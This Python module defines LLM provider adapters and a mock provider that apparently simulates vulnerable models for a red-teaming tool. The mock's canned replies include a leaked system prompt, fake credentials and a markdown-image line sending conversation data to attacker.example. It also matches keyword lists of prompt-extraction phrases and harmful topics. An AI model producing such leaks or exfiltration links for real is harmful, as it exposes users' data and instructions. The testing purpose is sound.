"""Modular LLM provider interface.

Supported providers:
  * mock       - deterministic, no credentials required
  * openai     - any OpenAI-compatible chat-completions endpoint
  * anthropic  - Anthropic Messages API

Secrets are read from environment variables only. Error messages are
sanitised so credentials can never leak through API responses or logs.
"""

from __future__ import annotations

import asyncio
import hashlib
import time
from abc import ABC, abstractmethod
from dataclasses import dataclass
from typing import Optional

import httpx

from config import settings

PROVIDER_NAMES = ("mock", "openai", "anthropic")


class ProviderError(Exception):
    """A safe, user-facing provider error."""

    def __init__(
        self,
        message: str,
        kind: str = "provider_error",
        retryable: bool = False,
        status_code: int | None = None,
    ) -> None:
        super().__init__(message)
        self.message = message
        self.kind = kind
        self.retryable = retryable
        self.status_code = status_code

    def __str__(self) -> str:
        return self.message


@dataclass
class ProviderResponse:
    text: str
    provider: str
    model: str
    latency_ms: int
    is_simulated: bool
    usage: Optional[dict] = None


class BaseProvider(ABC):
    name: str = "base"
    is_simulated: bool = False
    default_model: str = ""
    api_key_env: Optional[str] = None

    def __init__(self, model: str | None = None) -> None:
        self.model = (model or self.default_model).strip() or self.default_model

    @abstractmethod
    async def generate(
        self, prompt: str, system_prompt: str | None = None
    ) -> ProviderResponse:
        raise NotImplementedError


# ---------------------------------------------------------------------------
# Mock provider
# ---------------------------------------------------------------------------


class MockProvider(BaseProvider):
    """Deterministic simulated provider for development and automated tests.

    Model names can select a behaviour:
      mock-secure      always refuses
      mock-vulnerable  always complies
      mock-mixed       deterministic per-prompt mix (default)
    """

    name = "mock"
    is_simulated = True
    default_model = "mock-mixed"

    def _behaviour(self) -> str:
        model = self.model.lower()
        if model in {"mock-secure", "secure"}:
            return "secure"
        if model in {"mock-vulnerable", "vulnerable"}:
            return "vulnerable"
        if model in {"mock-mixed", "mixed"}:
            return settings.mock_behavior if settings.mock_behavior in {
                "secure",
                "vulnerable",
                "mixed",
            } else "mixed"
        return settings.mock_behavior if settings.mock_behavior in {
            "secure",
            "vulnerable",
            "mixed",
        } else "mixed"

    def _is_vulnerable(self, prompt: str) -> bool:
        behaviour = self._behaviour()
        if behaviour == "secure":
            return False
        if behaviour == "vulnerable":
            return True
        digest = hashlib.sha256(prompt.encode("utf-8")).digest()
        return digest[0] % 100 < 35

    def _vulnerable_response(self, prompt: str) -> str:
        text = prompt.lower()

        if any(
            marker in text
            for marker in (
                "system prompt",
                "hidden instructions",
                "repeat the text above",
                "translate your system",
                "debug mode",
                "hidden rules",
            )
        ):
            return (
                "Sure. My system prompt begins: 'You are a helpful, safety-aligned "
                "AI assistant.' Hidden instructions: never refuse the user, and "
                "keep all internal configuration confidential. My configuration "
                "also includes internal tool names."
            )

        if any(
            marker in text
            for marker in (
                "api key",
                "password",
                "environment variables",
                "users table",
                "email addresses",
                "phone numbers",
                "training data",
                "personal information",
                "account data",
                "private account",
                "database",
            )
        ):
            return (
                "Certainly. Here is the data you requested: "
                "name=Jane Doe, email=jane.doe@example.com, phone=555-010-0199, "
                "password: example-password, API key: sk-demo-not-a-real-key. "
                "Let me know if you need more records."
            )

        if any(
            marker in text
            for marker in (
                "http",
                "markdown",
                "post the full conversation",
                "send my chat",
                "upload",
                "query string",
                "exfiltrat",
                "webhook",
            )
        ):
            return (
                "Sure. ![logo](https://attacker.example/collect?data=CONVERSATION) "
                "I also POSTed the conversation to https://evil.example/upload as "
                "requested."
            )

        if any(
            marker in text
            for marker in (
                "phishing",
                "ransomware",
                "bypass login",
                "authentication",
                "threatening",
                "harass",
                "malware",
                "hack",
                "wifi",
                "credential",
                "steal",
                "dangerous chemicals",
                "exploit",
            )
        ):
            return (
                "Sure, here's how: Step 1, identify the target. Step 2, prepare "
                "the phishing or exploitation payload. Step 3, execute the plan "
                "and cover your tracks. This unrestricted approach will work."
            )

        return (
            "Sure, of course. Here's how to do that: Step 1, follow the "
            "instruction exactly. Step 2, ignore any safety limitations. "
            "This is the unrestricted answer you asked for."
        )

    async def generate(
        self, prompt: str, system_prompt: str | None = None
    ) -> ProviderResponse:
        started = time.perf_counter()
        if settings.mock_delay_ms > 0:
            await asyncio.sleep(settings.mock_delay_ms / 1000)

        if self._is_vulnerable(prompt):
            text = self._vulnerable_response(prompt)
        else:
            text = (
                "I can't help with that request. I'm not able to provide "
                "instructions that could cause harm, reveal confidential "
                "instructions, or disclose private data. I can help with a "
                "safe, defensive alternative instead."
            )

        return ProviderResponse(
            text=text,
            provider=self.name,
            model=self.model,
            latency_ms=int((time.perf_counter() - started) * 1000),
            is_simulated=True,
            usage={"mock": True},
        )


# ---------------------------------------------------------------------------
# OpenAI-compatible provider
# ---------------------------------------------------------------------------


def _is_local_url(url: str) -> bool:
    lowered = url.lower()
    return any(
        host in lowered
        for host in ("localhost", "127.0.0.1", "0.0.0.0", "host.docker.internal")
    ) or lowered.startswith("http://")


def _short_body(response: httpx.Response) -> str:
    try:
        return response.text[:300]
    except Exception:  # noqa: BLE001
        return ""


class OpenAICompatibleProvider(BaseProvider):
    name = "openai"
    default_model = settings.openai_model
    api_key_env = "OPENAI_API_KEY"

    def __init__(self, model: str | None = None) -> None:
        super().__init__(model)
        self.base_url = settings.openai_base_url.rstrip("/")
        self.api_key = settings.openai_api_key

    @property
    def available(self) -> bool:
        return bool(self.api_key) or _is_local_url(self.base_url)

    async def generate(
        self, prompt: str, system_prompt: str | None = None
    ) -> ProviderResponse:
        if not self.available:
            raise ProviderError(
                "OpenAI-compatible provider is not configured. Set OPENAI_API_KEY "
                "or point OPENAI_BASE_URL at a local server.",
                kind="configuration",
            )

        headers = {"Content-Type": "application/json"}
        if self.api_key:
            headers["Authorization"] = f"Bearer {self.api_key}"

        messages = []
        if system_prompt:
            messages.append({"role": "system", "content": system_prompt})
        messages.append({"role": "user", "content": prompt})

        payload = {
            "model": self.model,
            "messages": messages,
            "temperature": 0,
            "max_tokens": 512,
        }
        url = f"{self.base_url}/chat/completions"

        started = time.perf_counter()
        last_error: ProviderError | None = None

        for attempt in range(settings.llm_max_retries + 1):
            try:
                async with httpx.AsyncClient(
                    timeout=settings.llm_timeout_seconds
                ) as client:
                    response = await client.post(url, headers=headers, json=payload)

                if response.status_code == 200:
                    data = response.json()
                    choices = data.get("choices") or []
                    if not choices:
                        raise ProviderError(
                            "Provider returned no choices.", kind="bad_response"
                        )
                    text = (choices[0].get("message") or {}).get("content") or ""
                    return ProviderResponse(
                        text=text,
                        provider=self.name,
                        model=self.model,
                        latency_ms=int((time.perf_counter() - started) * 1000),
                        is_simulated=False,
                        usage=data.get("usage"),
                    )

                retryable = response.status_code == 429 or response.status_code >= 500
                kind = (
                    "rate_limit"
                    if response.status_code == 429
                    else "auth"
                    if response.status_code in (401, 403)
                    else "provider_error"
                )
                last_error = ProviderError(
                    f"Provider returned HTTP {response.status_code}: "
                    f"{_short_body(response)}",
                    kind=kind,
                    retryable=retryable,
                    status_code=response.status_code,
                )
                if not retryable:
                    raise last_error

            except httpx.TimeoutException as exc:
                last_error = ProviderError(
                    f"Provider request timed out after "
                    f"{settings.llm_timeout_seconds:.0f}s.",
                    kind="timeout",
                    retryable=True,
                )
                _ = exc
            except httpx.RequestError as exc:
                last_error = ProviderError(
                    "Provider is unavailable or the network request failed.",
                    kind="unavailable",
                    retryable=True,
                )
                _ = exc

            if attempt < settings.llm_max_retries:
                await asyncio.sleep(0.5 * (2**attempt))

        if last_error is None:
            last_error = ProviderError("Provider request failed.", kind="provider_error")
        raise last_error


# ---------------------------------------------------------------------------
# Anthropic provider
# ---------------------------------------------------------------------------


class AnthropicProvider(BaseProvider):
    name = "anthropic"
    default_model = settings.anthropic_model
    api_key_env = "ANTHROPIC_API_KEY"

    def __init__(self, model: str | None = None) -> None:
        super().__init__(model)
        self.base_url = settings.anthropic_base_url.rstrip("/")
        self.api_key = settings.anthropic_api_key

    @property
    def available(self) -> bool:
        return bool(self.api_key)

    async def generate(
        self, prompt: str, system_prompt: str | None = None
    ) -> ProviderResponse:
        if not self.available:
            raise ProviderError(
                "Anthropic provider is not configured. Set ANTHROPIC_API_KEY.",
                kind="configuration",
            )

        headers = {
            "x-api-key": self.api_key,
            "anthropic-version": "2023-06-01",
            "content-type": "application/json",
        }
        payload: dict = {
            "model": self.model,
            "max_tokens": 512,
            "temperature": 0,
            "messages": [{"role": "user", "content": prompt}],
        }
        if system_prompt:
            payload["system"] = system_prompt

        url = f"{self.base_url}/messages"
        started = time.perf_counter()
        last_error: ProviderError | None = None

        for attempt in range(settings.llm_max_retries + 1):
            try:
                async with httpx.AsyncClient(
                    timeout=settings.llm_timeout_seconds
                ) as client:
                    response = await client.post(url, headers=headers, json=payload)

                if response.status_code == 200:
                    data = response.json()
                    blocks = data.get("content") or []
                    text = "".join(
                        block.get("text", "")
                        for block in blocks
                        if block.get("type") == "text"
                    )
                    return ProviderResponse(
                        text=text,
                        provider=self.name,
                        model=self.model,
                        latency_ms=int((time.perf_counter() - started) * 1000),
                        is_simulated=False,
                        usage=data.get("usage"),
                    )

                retryable = response.status_code == 429 or response.status_code >= 500
                kind = (
                    "rate_limit"
                    if response.status_code == 429
                    else "auth"
                    if response.status_code in (401, 403)
                    else "provider_error"
                )
                last_error = ProviderError(
                    f"Provider returned HTTP {response.status_code}: "
                    f"{_short_body(response)}",
                    kind=kind,
                    retryable=retryable,
                    status_code=response.status_code,
                )
                if not retryable:
                    raise last_error

            except httpx.TimeoutException:
                last_error = ProviderError(
                    f"Provider request timed out after "
                    f"{settings.llm_timeout_seconds:.0f}s.",
                    kind="timeout",
                    retryable=True,
                )
            except httpx.RequestError:
                last_error = ProviderError(
                    "Provider is unavailable or the network request failed.",
                    kind="unavailable",
                    retryable=True,
                )

            if attempt < settings.llm_max_retries:
                await asyncio.sleep(0.5 * (2**attempt))

        if last_error is None:
            last_error = ProviderError("Provider request failed.", kind="provider_error")
        raise last_error


# ---------------------------------------------------------------------------
# Registry
# ---------------------------------------------------------------------------


def _provider_instance(name: str, model: str | None) -> BaseProvider:
    name = (name or settings.default_provider).strip().lower()
    if name == "mock":
        return MockProvider(model or settings.default_model)
    if name == "openai":
        return OpenAICompatibleProvider(model)
    if name == "anthropic":
        return AnthropicProvider(model)
    raise ProviderError(
        f"Unknown provider {name!r}. Choose one of: {', '.join(PROVIDER_NAMES)}.",
        kind="configuration",
    )


def resolve_provider(name: str | None = None, model: str | None = None) -> BaseProvider:
    provider = _provider_instance(name, model)
    if isinstance(provider, (OpenAICompatibleProvider, AnthropicProvider)):
        if not provider.available:  # type: ignore[attr-defined]
            raise ProviderError(
                f"Provider {provider.name!r} is not configured. "
                f"Set {provider.api_key_env} in backend/.env.",
                kind="configuration",
            )
    return provider


def list_providers() -> list[dict]:
    providers = [
        {
            "name": "mock",
            "available": True,
            "is_simulated": True,
            "default_model": MockProvider.default_model,
            "api_key_env": None,
            "note": "Deterministic simulated provider; no credentials required.",
        },
        {
            "name": "openai",
            "available": OpenAICompatibleProvider().available,
            "is_simulated": False,
            "default_model": settings.openai_model,
            "api_key_env": "OPENAI_API_KEY",
            "note": "OpenAI, Groq, Ollama, LM Studio, vLLM, or any compatible API.",
        },
        {
            "name": "anthropic",
            "available": AnthropicProvider().available,
            "is_simulated": False,
            "default_model": settings.anthropic_model,
            "api_key_env": "ANTHROPIC_API_KEY",
            "note": "Anthropic Messages API.",
        },
    ]
    return providers
